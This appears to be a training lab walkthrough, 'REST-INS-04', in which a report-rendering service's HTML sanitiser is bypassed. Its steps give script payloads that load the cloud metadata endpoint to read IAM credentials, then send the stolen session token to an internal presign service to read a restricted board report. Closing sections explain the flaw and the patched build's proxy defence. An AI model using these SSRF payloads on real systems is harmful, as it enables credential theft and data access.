# REST-INS-04 · A report that signs its own URL

## Goal

Read the Q4 board report, the object `2026/q4/board-report.txt` in the bucket `nexalink-board-reports`, inside a
report that the export service renders for you. The export service's role cannot read that bucket.

## Steps

1. Sign in at http://127.0.0.1:9080 as `maya.chen` (password `NexaLink!2026`, a workspace Owner) and create an API
   key on **Settings → API keys**. **Exports → Reports (preview)** posts `{title, html}` to
   `POST /api/v2/reports/render`; the answer has a `download_url` for the PDF. Scripts in the HTML run, so charts can
   be drawn from data.
2. Render a report with `<iframe src="http://169.254.169.254/latest/meta-data/iam/security-credentials/">`. The PDF
   shows only the heading: the sanitiser removed the attribute, because it names an internal address.
3. The sanitiser reads the HTML you send, not what a script writes into the page at run time. Render:

   ```html
   <h1>Q4 overview</h1>
   <script>
     var f = document.createElement('iframe');
     f.src = 'http://169.254.169.254/latest/meta-data/iam/security-credentials/';
     f.style.cssText = 'width:960px;height:760px;border:0';
     document.body.appendChild(f);
   </script>
   ```

   The PDF shows the role name, `nexalink-export-svc`. Render it again with the role name at the end of the frame's
   address: the PDF shows the role's credentials, including the long session `Token`.
4. The config service (**http://config.nexalink.internal/**, listed on its overview page) has a presign helper,
   `/cloud/presign`, that signs a storage URL for any instance presenting a valid metadata session token, and it
   answers browsers from any origin (CORS `*`). Copy the `Token` out of the PDF and render:

   ```html
   <h1>Board pack</h1>
   <script>
     fetch('http://config.nexalink.internal/cloud/presign', {method: 'POST',
       headers: {'Content-Type': 'application/json'},
       body: JSON.stringify({token: 'PASTE-THE-TOKEN', bucket: 'nexalink-board-reports',
                             key: '2026/q4/board-report.txt'})})
       .then(function (r) { return r.json(); })
       .then(function (d) {
         var f = document.createElement('iframe');
         f.src = d.url; f.style.cssText = 'width:960px;height:760px;border:0';
         document.body.appendChild(f);
       });
   </script>
   ```

   The presigned URL points at the internal storage endpoint (`storage.nexalink.internal:9000`), which the export
   service's browser can reach. The PDF shows the board report and its **report reference**, and the academy marks
   the lab solved.

## Why it works

Three things line up: a static sanitiser that cannot see what scripts build, a browser that loads every frame and
request without a destination check, and an internal signing service that trusts anything presenting a metadata
session token. The token is the export instance's own, read through the same browser.

## In the patched build

Every request of the browser goes through the policy proxy, which resolves each destination and refuses private and
link-local addresses. The script-built frame of `169.254.169.254` is refused at step 3 (and the config service would
be too), the render fails with "We couldn't fetch that URL." and the academy records the attempt as *blocked*.
